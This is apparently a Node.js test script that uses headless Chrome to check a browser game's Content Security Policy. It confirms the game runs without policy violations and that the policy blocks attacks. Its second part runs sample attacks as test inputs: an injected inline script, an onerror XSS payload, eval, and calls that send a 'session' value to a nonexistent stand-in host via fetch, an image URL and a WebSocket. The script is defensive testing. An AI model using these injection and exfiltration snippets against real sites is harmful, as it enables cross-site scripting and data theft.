// 내용 보안 정책(CSP) 점검 (헤드리스 Chrome, 빌드한 게임): 정책이 게임을 막지 않는지와, 막아야 할 것을 막는지를 같이 본다.
// 사용: VITE_ROOM_SERVER=ws://127.0.0.1:8797 npm run build → node tools/serve-dist.mjs dist 5300 → node tools/csp-check.mjs [사이트 주소]
//   환경 변수: POLICY (정책을 이 글로 바꿔 본다: 한 줄씩 빼 보며 왜 필요한지 확인할 때), SPOT_MS=4000 (자리마다 기다릴 시간)
// 1) 게임을 열어 혼자 하기로 들어가 측정 자리(?probe 의 이동 버튼)를 모두 돌며, 정책에 막힌 것(securitypolicyviolation)이 0 인지
// 2) 끼워 넣은 스크립트, eval, 다른 서버로 보내기·그림 받기가 실제로 막히는지 (csp-check.invalid 는 없는 주소라 어디로도 나가지 않는다)
import { execFileSync, spawn } from 'node:child_process'
import { createHash } from 'node:crypto'
import { existsSync, mkdtempSync } from 'node:fs'
import { tmpdir } from 'node:os'
import { join } from 'node:path'
import WebSocket from 'ws'

const SITE = (process.argv[2] ?? 'https://127.0.0.1:5300').replace(/\/+$/, '')
const SPOT_MS = Number(process.env.SPOT_MS ?? 4000)
const POLICY = process.env.POLICY ?? null
const CHROME = process.env.CHROME ?? ['/Applications/Google Chrome.app/Contents/MacOS/Google Chrome', 'C:/Program Files/Google/Chrome/Application/chrome.exe'].find((p) => existsSync(p))
const MALE = { gender: 'male', skinColor: '#eab892', hair: 'simpleParted', hairColor: '#bdbdbd', beard: true, top: 'peasant', bottom: 'peasant', shoes: 'peasant', hood: false, outfitColor: 'base', dye: { top: null, bottom: null, shoes: null }, height: 1, body: { head: 1, shoulders: 1, chest: 1, belly: 1, armThickness: 1, armLength: 1, legThickness: 1, legLength: 1 } }
const LOCAL_TLS = /^https:\/\/(127\.0\.0\.1|localhost)[:/]/.test(SITE + '/') ? [`--ignore-certificate-errors-spki-list=${localSpki()}`] : []
function localSpki() {
  const pub = execFileSync('openssl', ['x509', '-in', join(tmpdir(), 'serve-dist-cert', 'cert.pem'), '-pubkey', '-noout'])
  return createHash('sha256').update(execFileSync('openssl', ['pkey', '-pubin', '-outform', 'der'], { input: pub })).digest('base64')
}
const wait = (ms) => new Promise((r) => setTimeout(r, ms))

const port = 9300 + Math.floor(Math.random() * 600)
const proc = spawn(CHROME, ['--headless=new', `--remote-debugging-port=${port}`, `--user-data-dir=${mkdtempSync(join(tmpdir(), 'csp-'))}`, '--enable-gpu', '--ignore-gpu-blocklist', '--use-angle=metal', `--window-size=${process.env.WINDOW ?? '1000,800'}`, '--no-first-run', ...LOCAL_TLS, 'about:blank'], { stdio: 'ignore' })
let target
for (let i = 0; i < 200 && !target; i++) {
  await wait(200)
  target = await fetch(`http://127.0.0.1:${port}/json/list`).then((r) => r.json()).then((l) => l.find((t) => t.type === 'page')).catch(() => undefined)
}
const ws = new WebSocket(target.webSocketDebuggerUrl)
await new Promise((r) => ws.once('open', r))
let seq = 0
const pending = new Map()
const errors = []
ws.on('message', (raw) => {
  const m = JSON.parse(raw)
  if (m.id && pending.has(m.id)) pending.get(m.id)(m), pending.delete(m.id)
  if (m.method === 'Runtime.exceptionThrown') errors.push((m.params.exceptionDetails.exception?.description ?? m.params.exceptionDetails.text).slice(0, 200))
  // POLICY 를 줬으면 index.html 의 정책을 그 글로 바꿔 보낸다
  if (m.method === 'Fetch.requestPaused') swapPolicy(m.params)
})
const send = (method, params = {}) => new Promise((resolve) => (pending.set(++seq, resolve), ws.send(JSON.stringify({ id: seq, method, params }))))
const evaluate = async (expression) => (await send('Runtime.evaluate', { expression, awaitPromise: true, returnByValue: true })).result?.result?.value
const until = async (expression, ms) => {
  for (const end = Date.now() + ms; Date.now() < end; await wait(300)) if (await evaluate(expression).catch(() => false)) return true
  return false
}
async function swapPolicy({ requestId }) {
  const got = (await send('Fetch.getResponseBody', { requestId })).result
  const html = Buffer.from(got.body, got.base64Encoded ? 'base64' : 'utf8').toString('utf8')
  const out = html.replace(/(<meta http-equiv="Content-Security-Policy" content=")[^"]*/, (_, head) => head + POLICY)
  await send('Fetch.fulfillRequest', { requestId, responseCode: 200, responseHeaders: [{ name: 'content-type', value: 'text/html; charset=utf-8' }], body: Buffer.from(out).toString('base64') })
}

let failed = 0
const assert = (ok, label) => (console.log(ok ? 'OK  ' : 'FAIL', label), ok || failed++)

await send('Page.enable')
await send('Runtime.enable')
if (POLICY) await send('Fetch.enable', { patterns: [{ urlPattern: SITE + '/*', resourceType: 'Document', requestStage: 'Response' }] })
await send('Page.addScriptToEvaluateOnNewDocument', {
  source: `window.__csp = []
  document.addEventListener('securitypolicyviolation', (e) => window.__csp.push({ directive: e.effectiveDirective, blocked: e.blockedURI.slice(0, 80), sample: (e.sample || '').slice(0, 40) }))
  if (!sessionStorage.getItem('__seeded')) { localStorage.setItem('fishing-island-save-v1', ${JSON.stringify(JSON.stringify({ state: { look: MALE }, version: 5 }))}); sessionStorage.setItem('__seeded', '1') }`,
})
await send('Page.navigate', { url: SITE + '/?probe' })

console.log(`■ ${SITE}${POLICY ? ' (바꿔 본 정책)' : ''}`)
await until(`document.readyState !== 'loading'`, 30000)
const policy = await evaluate(`document.querySelector('meta[http-equiv="Content-Security-Policy"]')?.content ?? null`)
assert(!!policy, '페이지에 정책이 들어 있다')
console.log('    ' + (policy ?? '').split('; ').join('\n    '))
const first = await evaluate(`[...document.head.children].findIndex((e) => e.httpEquiv === 'Content-Security-Policy') < [...document.head.children].findIndex((e) => e.tagName === 'SCRIPT' || e.rel === 'stylesheet' || e.rel === 'preload')`)
assert(first, '정책이 코드·스타일을 부르는 태그보다 앞에 있다')

// 1) 게임이 막히지 않는가
const lobby = await until(`document.body.innerText.includes('혼자 하기') && !document.body.innerText.includes('배가 오가는 중')`, Number(process.env.WAIT_MS ?? 240000))
assert(lobby, '로딩이 끝나고 시작 창이 뜬다')
await evaluate(`[...document.querySelectorAll('button')].find((b) => b.innerText.includes('혼자 하기'))?.click()`)
const drawn = await until(`!!window.__render && window.__render.calls > 0`, 90000)
assert(drawn, `게임 화면을 그린다 (드로우 콜 ${await evaluate('window.__render?.calls ?? 0')})`)
await wait(SPOT_MS)
const spots = await evaluate(`[...document.querySelectorAll('button')].map((b) => b.innerText.trim()).filter((t) => /^(초원|섬) /.test(t))`)
for (const name of spots ?? []) {
  await evaluate(`[...document.querySelectorAll('button')].find((b) => b.innerText.trim() === ${JSON.stringify(name)})?.click()`)
  await wait(SPOT_MS)
}
assert((spots ?? []).length >= 4, `측정 자리 ${(spots ?? []).length}곳을 돌았다`)
const seen = (await evaluate('window.__csp')) ?? []
const kinds = [...new Map(seen.map((v) => [`${v.directive} ← ${v.blocked}${v.sample ? ' «' + v.sample + '»' : ''}`, v])).keys()]
assert(seen.length === 0, `게임을 하는 동안 정책에 막힌 것 0 (실제 ${seen.length}건, ${kinds.length}종)`)
for (const k of kinds.slice(0, 20)) console.log('      ' + k)
assert(errors.length === 0, `페이지 오류 0 (실제 ${errors.length}${errors.length ? ': ' + errors[0] : ''})`)

// 2) 막아야 할 것을 막는가
const attack = await evaluate(`(async () => {
  window.__csp = []
  const out = {}
  const s = document.createElement('script'); s.textContent = 'window.__inline = 1'; document.head.appendChild(s)
  out.inline = window.__inline === 1
  const d = document.createElement('div'); d.innerHTML = '<img src="x" onerror="window.__onerror = 1">'; document.body.appendChild(d)
  // 도구(CDP)가 직접 부른 eval 은 크롬이 정책에서 빼 준다. 그래서 페이지의 타이머가 부르게 한다 (글자 타이머도 eval 과 같은 규칙)
  setTimeout('window.__timer = 1', 0)
  setTimeout(() => { try { window.__eval = eval('1 + 1') === 2 } catch { window.__eval = false } try { window.__fn = new Function('return 1')() === 1 } catch { window.__fn = false } }, 0)
  const ext = document.createElement('script'); ext.src = 'https://csp-check.invalid/x.js'; document.head.appendChild(ext)
  await fetch('https://csp-check.invalid/steal?session=x').catch(() => null)
  new Image().src = 'https://csp-check.invalid/steal.png?session=x'
  try { new WebSocket('wss://csp-check.invalid/') } catch {}
  await new Promise((r) => setTimeout(r, 1500))
  out.onerror = window.__onerror === 1
  out.eval = window.__eval; out.fn = window.__fn; out.timer = window.__timer === 1
  out.blocked = window.__csp.map((v) => v.directive + ' ← ' + v.blocked)
  return out
})()`)
const blocked = (dir, what) => attack.blocked.some((b) => b.startsWith(dir) && b.includes(what))
assert(!attack.inline, '끼워 넣은 <script> 글은 돌지 않는다')
assert(!attack.onerror, '끼워 넣은 onerror= 속성은 돌지 않는다')
assert(attack.eval === false && attack.fn === false && !attack.timer, 'eval, new Function, 글자 타이머는 막힌다')
assert(blocked('script-src', 'csp-check.invalid'), '다른 서버의 스크립트 파일은 막힌다')
assert(blocked('connect-src', 'https://csp-check.invalid'), '다른 서버로 보내기(fetch)는 막힌다')
assert(blocked('connect-src', 'wss://csp-check.invalid'), '다른 서버로 웹소켓 열기는 막힌다')
assert(blocked('img-src', 'csp-check.invalid'), '다른 서버 그림 주소로 값 실어 보내기는 막힌다')

console.log(failed ? `\n실패 ${failed}` : '\n모두 통과')
ws.close()
proc.kill()
process.exit(failed ? 1 : 0)
